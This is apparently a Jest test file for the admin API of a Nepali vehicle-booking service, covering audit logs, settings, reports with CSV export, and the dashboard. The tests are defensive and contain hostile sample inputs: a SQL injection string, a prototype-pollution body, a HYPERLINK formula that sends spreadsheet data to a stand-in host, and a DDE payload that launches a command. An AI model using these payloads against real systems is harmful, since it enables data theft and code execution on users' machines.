import { csvCell, toCsv } from '../src/admin/manage.util';
import { fromKtm } from '../src/common/time';
import { Catalog, seedCatalog } from './fixtures';
import { resetDb, Signed, signInStaff, signUpCustomer, TestApp } from './helpers';
import { ADMIN, createManageApp, makeBooking, makePayment, parseCsv } from './manage-helpers';

/** A Kathmandu wall-clock time on 10 March 2026 plus `day` days. */
const ktm = (day: number, hour = 12, minute = 0) => fromKtm(2026, 3, 10 + day, hour, minute);
const RANGE = { from: '2026-03-10', to: '2026-03-11' };

describe('audit trail, settings, reports and dashboard', () => {
  let t: TestApp;
  let root: Signed;
  let admin: Signed;

  beforeAll(async () => {
    t = await createManageApp();
  });
  beforeEach(async () => {
    await resetDb(t);
    root = await signInStaff(t, 'SUPER_ADMIN');
    admin = await signInStaff(t, 'ADMIN');
  });
  afterAll(() => t.close());

  describe('audit viewer', () => {
    beforeEach(async () => {
      // The log is append-only (UPDATE and DELETE are refused by a trigger); TRUNCATE is how tests clear it.
      await t.prisma.$executeRaw`TRUNCATE "AuditLog"`;
      const at = (h: number) => new Date(Date.UTC(2026, 0, 10, h));
      await t.prisma.auditLog.createMany({
        data: [
          { actorId: root.id, actorRole: 'SUPER_ADMIN', action: 'user.role_changed', targetType: 'User', targetId: 'u1', createdAt: at(1) },
          { actorId: root.id, actorRole: 'SUPER_ADMIN', action: 'user.suspended', targetType: 'User', targetId: 'u2', createdAt: at(2) },
          { actorId: admin.id, actorRole: 'ADMIN', action: 'promo.created', targetType: 'PromoCode', targetId: 'p1', createdAt: at(3) },
          { actorId: admin.id, actorRole: 'ADMIN', action: 'user.suspended', targetType: 'User', targetId: 'u1', createdAt: at(4) },
          { action: 'payment.succeeded', targetType: 'Payment', targetId: 'pay1', createdAt: at(5) },
        ],
      });
    });

    const list = (query: object = {}) => t.http.get(`${ADMIN}/audit-logs`).query(query).set(admin.auth);
    const actions = async (query: object) => (await list(query).expect(200)).body.items.map((r: { action: string }) => r.action);

    it('pages through entries, newest first', async () => {
      const first = await list({ pageSize: 2 }).expect(200);
      expect(first.body).toMatchObject({ total: 5, page: 1, pageSize: 2 });
      expect(first.body.items.map((r: { action: string }) => r.action)).toEqual(['payment.succeeded', 'user.suspended']);
      expect((await list({ pageSize: 2, page: 3 }).expect(200)).body.items.map((r: { action: string }) => r.action)).toEqual(['user.role_changed']);
      expect(first.body.items[1]).toMatchObject({ actorId: admin.id, actorRole: 'ADMIN', targetType: 'User', targetId: 'u1' });
    });

    it('filters by actor, action prefix, target and dates', async () => {
      expect(await actions({ actorId: root.id })).toEqual(['user.suspended', 'user.role_changed']);
      expect(await actions({ action: 'user.' })).toEqual(['user.suspended', 'user.suspended', 'user.role_changed']);
      expect(await actions({ action: 'user.role' })).toEqual(['user.role_changed']);
      expect(await actions({ targetType: 'User', targetId: 'u1' })).toEqual(['user.suspended', 'user.role_changed']);
      expect(await actions({ targetType: 'Payment' })).toEqual(['payment.succeeded']);
      expect(await actions({ from: '2026-01-10T02:00:00Z', to: '2026-01-10T04:00:00Z' })).toEqual(['promo.created', 'user.suspended']);
      expect(await actions({ actorId: admin.id, action: 'user.', from: '2026-01-10T00:00:00Z' })).toEqual(['user.suspended']);
      expect(await actions({ actorId: 'nobody' })).toEqual([]);
    });

    it('rejects bad filters, including anything that could act as a pattern', async () => {
      await list({ action: 'user%' }).expect(400);
      await list({ action: '_' .repeat(61) }).expect(400);
      await list({ action: "x' OR 1=1 --" }).expect(400);
      await list({ targetType: 'User;' }).expect(400);
      await list({ from: 'yesterday' }).expect(400);
      await list({ from: '2026-01-10T04:00:00Z', to: '2026-01-10T02:00:00Z' }).expect(400);
      await list({ pageSize: 500 }).expect(400);
      await list({ sort: 'actorId' }).expect(400);
    });

    it('has no way to change or remove an entry', async () => {
      const id = (await t.prisma.auditLog.findFirstOrThrow()).id;
      for (const res of [
        await t.http.delete(`${ADMIN}/audit-logs/${id}`).set(root.auth),
        await t.http.patch(`${ADMIN}/audit-logs/${id}`).set(root.auth).send({ action: 'nothing.happened' }),
        await t.http.post(`${ADMIN}/audit-logs`).set(root.auth).send({ action: 'made.up' }),
        await t.http.delete(`${ADMIN}/audit-logs`).set(root.auth),
      ]) expect(res.status).toBe(404);
      expect(await t.prisma.auditLog.count()).toBe(5);
    });
  });

  describe('settings', () => {
    const url = `${ADMIN}/settings`;

    it('reads the current settings and changes some of them', async () => {
      const before = await t.http.get(url).set(root.auth).expect(200);
      expect(before.body).toMatchObject({ holdMinutes: 6, advancePercent: 20, cashConfirmationRequired: true });
      const tiers = [{ minHoursBefore: 72, refundPercent: 100 }, { minHoursBefore: 24, refundPercent: 40 }];
      const res = await t.http.patch(url).set(root.auth).send({ holdMinutes: 10, supportEmail: ' Help@Example.test ', fullPaymentRefundTiers: tiers }).expect(200);
      expect(res.body).toMatchObject({ holdMinutes: 10, supportEmail: 'help@example.test', fullPaymentRefundTiers: tiers, advancePercent: 20 });
      expect((await t.http.get(url).set(root.auth).expect(200)).body).toMatchObject({ holdMinutes: 10, fullPaymentRefundTiers: tiers });
      expect((await t.prisma.setting.findMany()).map((s) => s.key).sort()).toEqual(['fullPaymentRefundTiers', 'holdMinutes', 'supportEmail']);

      const log = await t.prisma.auditLog.findFirstOrThrow({ where: { action: 'settings.updated' } });
      expect(log).toMatchObject({ actorId: root.id, actorRole: 'SUPER_ADMIN', targetType: 'Setting', meta: { keys: ['fullPaymentRefundTiers', 'holdMinutes', 'supportEmail'] } });
      expect(await t.prisma.auditLog.count({ where: { action: 'settings.updated' } })).toBe(1);
    });

    it('answers 400 for values outside the allowed range, and writes nothing', async () => {
      const bad = async (body: object) => {
        const res = await t.http.patch(url).set(root.auth).send(body).expect(400);
        return res.body;
      };
      expect((await bad({ holdMinutes: 1 })).code).toBe('INVALID_SETTINGS');
      expect((await bad({ holdMinutes: 61 })).message.join(' ')).toMatch(/holdMinutes/);
      await bad({ advancePercent: 95 });
      await bad({ maxUnpaidBookings: 0 });
      // One bad value sinks the whole request, the good one included.
      await bad({ holdMinutes: 12, maxAdvanceDays: 10_000 });
      await bad({ holdMinutes: '10' });
      await bad({ holdMinutes: 7.5 });
      await bad({ cashConfirmationRequired: 'yes' });
      await bad({ supportEmail: 'not-an-email' });
      await bad({ fullPaymentRefundTiers: [{ minHoursBefore: 48, refundPercent: 150 }] });
      await bad({ fullPaymentRefundTiers: [{ minHoursBefore: 48 }] });
      await bad({ fullPaymentRefundTiers: [{ minHoursBefore: 48, refundPercent: 50, note: 'extra' }] });
      await bad({ fullPaymentRefundTiers: 'none' });
      await bad({ refundTransactionFeePaisa: -1 });
      await bad({ refundTransactionFeePaisa: 10.5 });
      await bad({});
      expect(await t.prisma.setting.count()).toBe(0);
      expect(await t.prisma.auditLog.count({ where: { action: 'settings.updated' } })).toBe(0);
      expect((await t.http.get(url).set(root.auth).expect(200)).body.holdMinutes).toBe(6);
    });

    it('refuses settings that do not exist', async () => {
      await t.http.patch(url).set(root.auth).send({ jwtSecret: 'x' }).expect(400);
      await t.http.patch(url).set(root.auth).send({ holdMinutes: 10, paymentSimulator: true }).expect(400);
      await t.http.patch(url).set(root.auth).send({ __proto__: { holdMinutes: 10 }, constructor: { prototype: {} } }).expect(400);
      expect(await t.prisma.setting.count()).toBe(0);
    });
  });

  describe('reports', () => {
    let c: Catalog;
    let customer: Signed;
    let fin: Signed;

    beforeEach(async () => {
      c = await seedCatalog(t);
      customer = await signUpCustomer(t);
      fin = await signInStaff(t, 'FINANCE_MANAGER');
    });

    const report = (name: string, query: object = RANGE, who: Signed = fin) => t.http.get(`${ADMIN}/reports/${name}`).query(query).set(who.auth);
    const book = (data: Partial<Parameters<typeof makeBooking>[1]>) =>
      makeBooking(t, { userId: customer.id, vehicleId: c.car1.id, pickupLocationId: c.ktm.id, destinationLocationId: c.pkr.id, ...data });

    it('needs a real range of at most 366 days', async () => {
      for (const name of ['bookings', 'revenue', 'top-routes', 'vehicle-utilisation']) {
        await report(name, {}).expect(400);
        await report(name, { from: '2026-03-10' }).expect(400);
        await report(name, { from: '2026-03-11', to: '2026-03-10' }).expect(400);
        await report(name, { from: '2026-02-30', to: '2026-03-10' }).expect(400);
        await report(name, { from: '10/03/2026', to: '11/03/2026' }).expect(400);
        await report(name, { from: '2026-03-10T00:00:00Z', to: '2026-03-11' }).expect(400);
        await report(name, { from: '2025-01-01', to: '2026-01-02' }).expect(400);
        await report(name, { ...RANGE, format: 'xlsx' }).expect(400);
        await report(name, { ...RANGE, groupBy: 'userId' }).expect(400);
        await report(name, { from: '2025-01-01', to: '2026-01-01' }).expect(200);
        await report(name, { from: '2026-03-10', to: '2026-03-10' }).expect(200);
      }
      await report('top-routes', { ...RANGE, limit: 0 }).expect(400);
      await report('top-routes', { ...RANGE, limit: 501 }).expect(400);
    });

    it('counts bookings by Kathmandu day and status', async () => {
      await book({ createdAt: ktm(0, 0, 15), status: 'CONFIRMED', totalPaisa: 1_000_000 });
      await book({ createdAt: ktm(0, 23, 50), status: 'CONFIRMED', totalPaisa: 500_000 });
      await book({ createdAt: ktm(0, 9), status: 'CANCELLED', totalPaisa: 300_000 });
      await book({ createdAt: ktm(1, 9), status: 'COMPLETED', totalPaisa: 700_000 });
      // Just outside the range on either side.
      await book({ createdAt: ktm(-1, 23, 59) });
      await book({ createdAt: ktm(2, 0, 0) });

      const res = await report('bookings').expect(200);
      expect(res.body).toEqual({
        from: '2026-03-10',
        to: '2026-03-11',
        rows: [
          { day: '2026-03-10', status: 'CANCELLED', count: 1, totalPaisa: 300_000 },
          { day: '2026-03-10', status: 'CONFIRMED', count: 2, totalPaisa: 1_500_000 },
          { day: '2026-03-11', status: 'COMPLETED', count: 1, totalPaisa: 700_000 },
        ],
      });

      const csv = await report('bookings', { ...RANGE, format: 'csv' }).expect(200);
      expect(csv.headers['content-type']).toBe('text/csv; charset=utf-8');
      expect(csv.headers['content-disposition']).toBe('attachment; filename="bookings_2026-03-10_2026-03-11.csv"');
      expect(csv.headers['cache-control']).toMatch(/no-store/);
      expect(parseCsv(csv.text)).toEqual([
        ['day', 'status', 'bookings', 'total_paisa'],
        ['2026-03-10', 'CANCELLED', '1', '300000'],
        ['2026-03-10', 'CONFIRMED', '2', '1500000'],
        ['2026-03-11', 'COMPLETED', '1', '700000'],
      ]);
    });

    it('revenue is credited payments less settled refunds, by day and by method', async () => {
      const cashBooking = await book({ paymentMethod: 'CASH' });
      const b = await book({});
      const ips = await makePayment(t, { bookingId: b.id, userId: customer.id, amountPaisa: 1_000_000, method: 'CONNECT_IPS', verifiedAt: ktm(0, 10) });
      const cash = await makePayment(t, { bookingId: cashBooking.id, userId: customer.id, amountPaisa: 500_000, method: 'CASH', verifiedAt: ktm(0, 0, 5) });
      await makePayment(t, { bookingId: b.id, userId: customer.id, amountPaisa: 400_000, method: 'CARD', verifiedAt: ktm(1, 23, 55) });
      // Not money in: a failed attempt, an open attempt, and payments outside the range.
      await makePayment(t, { bookingId: b.id, userId: customer.id, amountPaisa: 999_999, status: 'FAILED', verifiedAt: ktm(0, 11) });
      await makePayment(t, { bookingId: b.id, userId: customer.id, amountPaisa: 888_888, status: 'INITIATED', verifiedAt: ktm(0, 11) });
      await makePayment(t, { bookingId: b.id, userId: customer.id, amountPaisa: 777_777, verifiedAt: ktm(-1, 23, 59) });
      await makePayment(t, { bookingId: b.id, userId: customer.id, amountPaisa: 666_666, verifiedAt: ktm(2, 0, 0) });

      const refund = (data: { amountPaisa: number; status: 'REQUESTED' | 'APPROVED' | 'REJECTED' | 'SETTLED'; surplus?: boolean; paymentId?: string; bookingId?: string; settledAt?: Date }) =>
        t.prisma.refund.create({ data: { bookingId: b.id, reason: 'test', requestedById: customer.id, ...data } });
      // 200,000 of the cash payment was never credited to the booking; settling its return is not a loss of revenue.
      await refund({ amountPaisa: 200_000, status: 'SETTLED', surplus: true, paymentId: cash.id, bookingId: cashBooking.id, settledAt: ktm(1, 9) });
      await refund({ amountPaisa: 150_000, status: 'SETTLED', paymentId: ips.id, settledAt: ktm(1, 9) });
      await refund({ amountPaisa: 50_000, status: 'SETTLED', bookingId: cashBooking.id, settledAt: ktm(1, 10) });
      // Not money out: not settled yet, refused, or settled outside the range.
      await refund({ amountPaisa: 70_000, status: 'APPROVED', paymentId: ips.id });
      await refund({ amountPaisa: 60_000, status: 'REQUESTED', paymentId: ips.id });
      await refund({ amountPaisa: 40_000, status: 'REJECTED', paymentId: ips.id });
      await refund({ amountPaisa: 30_000, status: 'SETTLED', paymentId: ips.id, settledAt: ktm(2, 0, 1) });

      const res = await report('revenue').expect(200);
      expect(res.body.total).toEqual({ creditedPaisa: 1_700_000, refundedPaisa: 200_000, netPaisa: 1_500_000 });
      expect(res.body.byDay).toEqual([
        { day: '2026-03-10', creditedPaisa: 1_300_000, refundedPaisa: 0, netPaisa: 1_300_000 },
        { day: '2026-03-11', creditedPaisa: 400_000, refundedPaisa: 200_000, netPaisa: 200_000 },
      ]);
      expect(res.body.byMethod).toEqual([
        { method: 'CARD', creditedPaisa: 400_000, refundedPaisa: 0, netPaisa: 400_000 },
        { method: 'CASH', creditedPaisa: 300_000, refundedPaisa: 50_000, netPaisa: 250_000 },
        { method: 'CONNECT_IPS', creditedPaisa: 1_000_000, refundedPaisa: 150_000, netPaisa: 850_000 },
      ]);
      expect(res.body.rows).toContainEqual({ day: '2026-03-11', method: 'CONNECT_IPS', payments: 0, creditedPaisa: 0, refunds: 1, refundedPaisa: 150_000, netPaisa: -150_000 });

      const csv = await report('revenue', { ...RANGE, format: 'csv' }).expect(200);
      expect(csv.headers['content-type']).toBe('text/csv; charset=utf-8');
      expect(csv.headers['content-disposition']).toBe('attachment; filename="revenue_2026-03-10_2026-03-11.csv"');
      const rows = parseCsv(csv.text);
      expect(rows[0]).toEqual(['day', 'method', 'payments', 'credited_paisa', 'refunds', 'refunded_paisa', 'net_paisa']);
      expect(rows).toContainEqual(['2026-03-10', 'CASH', '1', '300000', '0', '0', '300000']);
      // A negative amount the server computed stays a number.
      expect(rows).toContainEqual(['2026-03-11', 'CONNECT_IPS', '0', '0', '1', '150000', '-150000']);
      expect(rows).toHaveLength(6);
    });

    it('ranks city pairs, folding airports and hotels into their city', async () => {
      for (let i = 0; i < 3; i++) await book({ createdAt: ktm(0), pickupLocationId: i ? c.airport.id : c.ktm.id, destinationLocationId: i === 2 ? c.hotel.id : c.pkr.id, totalPaisa: 1_000_000 });
      await book({ createdAt: ktm(1), pickupLocationId: c.hotel.id, destinationLocationId: c.airport.id, status: 'COMPLETED', totalPaisa: 900_000 });
      // Not counted: abandoned, cancelled, no destination, outside the range.
      await book({ createdAt: ktm(0), status: 'EXPIRED' });
      await book({ createdAt: ktm(0), status: 'CANCELLED' });
      await book({ createdAt: ktm(0), status: 'HELD' });
      await book({ createdAt: ktm(0), destinationLocationId: undefined });
      await book({ createdAt: ktm(5) });

      const res = await report('top-routes').expect(200);
      expect(res.body.rows).toEqual([
        { fromCityId: c.ktm.id, from: 'Kathmandu', toCityId: c.pkr.id, to: 'Pokhara', bookings: 3, totalPaisa: 3_000_000 },
        { fromCityId: c.pkr.id, from: 'Pokhara', toCityId: c.ktm.id, to: 'Kathmandu', bookings: 1, totalPaisa: 900_000 },
      ]);
      expect((await report('top-routes', { ...RANGE, limit: 1 }).expect(200)).body.rows).toHaveLength(1);
      const csv = await report('top-routes', { ...RANGE, format: 'csv' }).expect(200);
      expect(csv.headers['content-disposition']).toBe('attachment; filename="top-routes_2026-03-10_2026-03-11.csv"');
      expect(parseCsv(csv.text)).toEqual([['from', 'to', 'bookings', 'total_paisa'], ['Kathmandu', 'Pokhara', '3', '3000000'], ['Pokhara', 'Kathmandu', '1', '900000']]);
    });

    it('vehicle utilisation is booked hours over the hours in the period', async () => {
      const allocate = async (vehicleId: string, from: Date, to: Date, status: 'CONFIRMED' | 'COMPLETED' | 'CANCELLED' | 'HELD', active = true) => {
        const b = await book({ vehicleId, status, pickupAt: from, endAt: to });
        await t.prisma.vehicleAllocation.create({ data: { vehicleId, kind: 'BOOKING', bookingId: b.id, startsAt: from, endsAt: to, active } });
      };
      // 12 hours inside the range, and a trip that began the evening before: only its 2 hours inside count.
      await allocate(c.car1.id, ktm(0, 6), ktm(0, 18), 'CONFIRMED');
      await allocate(c.car1.id, ktm(-1, 20), ktm(0, 2), 'COMPLETED');
      // Ends after the range: 6 hours inside.
      await allocate(c.car2.id, ktm(1, 18), ktm(2, 12), 'CONFIRMED');
      await allocate(c.car2.id, ktm(0, 6), ktm(0, 18), 'CANCELLED', false);
      await allocate(c.selfDrive.id, ktm(0, 6), ktm(0, 18), 'HELD');
      await t.prisma.vehicleAllocation.create({ data: { vehicleId: c.selfDrive.id, kind: 'BLOCK', startsAt: ktm(1, 0), endsAt: ktm(1, 9), reason: 'Service' } });

      const res = await report('vehicle-utilisation').expect(200);
      expect(res.body.periodHours).toBe(48);
      expect(res.body.items).toEqual([
        { vehicleId: c.car1.id, name: 'Atlas EV', plateNumber: 'BA 1 PA 1001', bookedHours: 14, blockedHours: 0, utilisation: 0.2917 },
        { vehicleId: c.car2.id, name: 'Compact SUV', plateNumber: 'BA 1 PA 1002', bookedHours: 6, blockedHours: 0, utilisation: 0.125 },
        { vehicleId: c.selfDrive.id, name: 'City Hatch', plateNumber: 'BA 1 PA 1003', bookedHours: 0, blockedHours: 9, utilisation: 0 },
      ]);
      const csv = await report('vehicle-utilisation', { ...RANGE, format: 'csv' }).expect(200);
      expect(csv.headers['content-type']).toBe('text/csv; charset=utf-8');
      expect(csv.headers['content-disposition']).toMatch(/^attachment; filename="vehicle-utilisation_/);
      expect(parseCsv(csv.text)[1]).toEqual(['Atlas EV', 'BA 1 PA 1001', '14', '0', '48', '0.2917']);
    });

    it('text that a spreadsheet would run as a formula is neutralised in every export', async () => {
      const evil = '=HYPERLINK("http://evil.example/?x="&A1,"Click, here")';
      await t.prisma.location.update({ where: { id: c.ktm.id }, data: { name: evil } });
      await t.prisma.location.update({ where: { id: c.pkr.id }, data: { name: '@SUM(1+1)*cmd|\' /C calc\'!A0' } });
      await t.prisma.vehicle.update({ where: { id: c.car1.id }, data: { name: '+1+1', plateNumber: '-2+3' } });
      await t.prisma.vehicle.update({ where: { id: c.car2.id }, data: { name: '\tTabbed', plateNumber: '\r=1' } });
      await book({ createdAt: ktm(0) });

      const routes = parseCsv((await report('top-routes', { ...RANGE, format: 'csv' }).expect(200)).text);
      expect(routes[1][0]).toBe(`'${evil}`);
      expect(routes[1][1]).toBe("'@SUM(1+1)*cmd|' /C calc'!A0");
      const vehicles = parseCsv((await report('vehicle-utilisation', { ...RANGE, format: 'csv' }).expect(200)).text);
      const names = vehicles.slice(1).map((r) => [r[0], r[1]]);
      expect(names).toContainEqual(["'+1+1", "'-2+3"]);
      expect(names).toContainEqual(["'\tTabbed", "'\r=1"]);
      // No cell in either file begins with a character a spreadsheet treats as a formula.
      for (const cell of [...routes, ...vehicles].flat()) expect(cell).not.toMatch(/^[=+\-@\t\r]/);
      // JSON is data, not a spreadsheet: it keeps the text as stored.
      expect((await report('top-routes').expect(200)).body.rows[0].from).toBe(evil);
    });

    it('csv cells are escaped and quoted correctly', () => {
      for (const lead of ['=', '+', '-', '@', '\t', '\r']) expect(csvCell(`${lead}1+1`)).toMatch(/^"?'/);
      expect(csvCell('=1+1')).toBe("'=1+1");
      expect(csvCell('-5')).toBe("'-5");
      expect(csvCell(-5)).toBe('-5');
      expect(csvCell('plain')).toBe('plain');
      expect(csvCell('a,b')).toBe('"a,b"');
      expect(csvCell('say "hi"')).toBe('"say ""hi"""');
      expect(csvCell('two\nlines')).toBe('"two\nlines"');
      expect(csvCell('=A1,"x"')).toBe('"\'=A1,""x"""');
      expect(csvCell(' =not-leading')).toBe(' =not-leading');
      expect(csvCell(null)).toBe('');
      expect(csvCell(undefined)).toBe('');
      expect(csvCell(Number.NaN)).toBe('');
      expect(csvCell(true)).toBe('true');
      expect(csvCell(new Date(Date.UTC(2026, 0, 2)))).toBe('2026-01-02T00:00:00.000Z');
      expect(toCsv(['a', 'b'], [['x', 1], ['=y', null]])).toBe("a,b\r\nx,1\r\n'=y,\r\n");
      expect(parseCsv(toCsv(['h'], [['a,"b"\r\nc']]))).toEqual([['h'], ['a,"b"\r\nc']]);
    });
  });

  describe('dashboard', () => {
    it('counts what needs attention and what came in', async () => {
      const c = await seedCatalog(t);
      const customer = await signUpCustomer(t);
      const book = (data: Partial<Parameters<typeof makeBooking>[1]>) => makeBooking(t, { userId: customer.id, vehicleId: c.car1.id, pickupLocationId: c.ktm.id, destinationLocationId: c.pkr.id, ...data });
      const b = await book({ status: 'PENDING_CONFIRMATION' });
      await book({ status: 'PENDING_CONFIRMATION' });
      await book({ status: 'CONFIRMED' });
      await book({ status: 'PENDING_CONFIRMATION', createdAt: new Date(Date.now() - 40 * 86_400_000) });
      const pay = await makePayment(t, { bookingId: b.id, userId: customer.id, amountPaisa: 800_000 });
      await makePayment(t, { bookingId: b.id, userId: customer.id, amountPaisa: 5_000_000, verifiedAt: new Date(Date.now() - 400 * 86_400_000) });
      const refund = (status: 'REQUESTED' | 'APPROVED' | 'SETTLED', extra: object = {}) =>
        t.prisma.refund.create({ data: { bookingId: b.id, paymentId: pay.id, amountPaisa: 100_000, reason: 'test', requestedById: customer.id, status, ...extra } });
      await refund('REQUESTED');
      await refund('REQUESTED');
      await refund('APPROVED');
      await refund('SETTLED', { settledAt: new Date() });
      const file = await t.prisma.storedFile.create({ data: { key: `identity/${'a'.repeat(32)}.png`, mime: 'image/png', size: 1, sha256: 'x', purpose: 'identity' } });
      await t.prisma.userDocument.create({ data: { userId: customer.id, type: 'PASSPORT', fileId: file.id } });
      await t.prisma.userDocument.create({ data: { userId: customer.id, type: 'NATIONAL_ID', fileId: file.id, status: 'APPROVED' } });
      await t.prisma.vehicleDocument.create({ data: { vehicleId: c.car1.id, type: 'bluebook', fileId: file.id } });

      const res = await t.http.get(`${ADMIN}/dashboard`).set(admin.auth).expect(200);
      expect(res.body).toMatchObject({
        bookings: { today: { total: 3, byStatus: { PENDING_CONFIRMATION: 2, CONFIRMED: 1 } }, thisWeek: { total: 3, byStatus: { PENDING_CONFIRMATION: 2, CONFIRMED: 1 } } },
        pendingConfirmations: 3,
        pendingRefunds: 2,
        refundsAwaitingSettlement: 1,
        pendingDocumentReviews: 2,
        activeVehicles: 3,
        revenue: {
          today: { creditedPaisa: 800_000, refundedPaisa: 100_000, netPaisa: 700_000 },
          thisMonth: { creditedPaisa: 800_000, refundedPaisa: 100_000, netPaisa: 700_000 },
        },
      });
    });

    it('shows the last ten audit entries only to those who may read the audit trail', async () => {
      await t.prisma.auditLog.createMany({ data: Array.from({ length: 12 }, (_, i) => ({ action: `test.entry_${i}`, ip: '203.0.113.9', meta: { n: i }, createdAt: new Date(Date.now() + i * 1000) })) });
      const mine = await t.http.get(`${ADMIN}/dashboard`).set(admin.auth).expect(200);
      expect(mine.body.recentAudit).toHaveLength(10);
      expect(mine.body.recentAudit[0].action).toBe('test.entry_11');
      expect(mine.body.recentAudit[9].action).toBe('test.entry_2');

      for (const role of ['OPERATIONS_MANAGER', 'FINANCE_MANAGER', 'SUPPORT_AGENT'] as const) {
        const who = await signInStaff(t, role);
        const res = await t.http.get(`${ADMIN}/dashboard`).set(who.auth).expect(200);
        expect(res.body).not.toHaveProperty('recentAudit');
        expect(JSON.stringify(res.body)).not.toContain('test.entry');
        expect(res.body.activeVehicles).toBe(0);
        await t.http.get(`${ADMIN}/audit-logs`).set(who.auth).expect(403);
      }
    });
  });
});

describe('settings: every setting can be changed through the admin API', () => {
  it('has a patch field for each key in the settings schema', async () => {
    const { settingsSchema } = await import('../src/settings/settings.service');
    const source = (await import('fs')).readFileSync(require.resolve('../src/admin/manage.settings.controller.ts'), 'utf8');
    const missing = Object.keys(settingsSchema.shape).filter((k) => !new RegExp(`\\b${k}\\?:`).test(source));
    expect(missing).toEqual([]);
  });
});
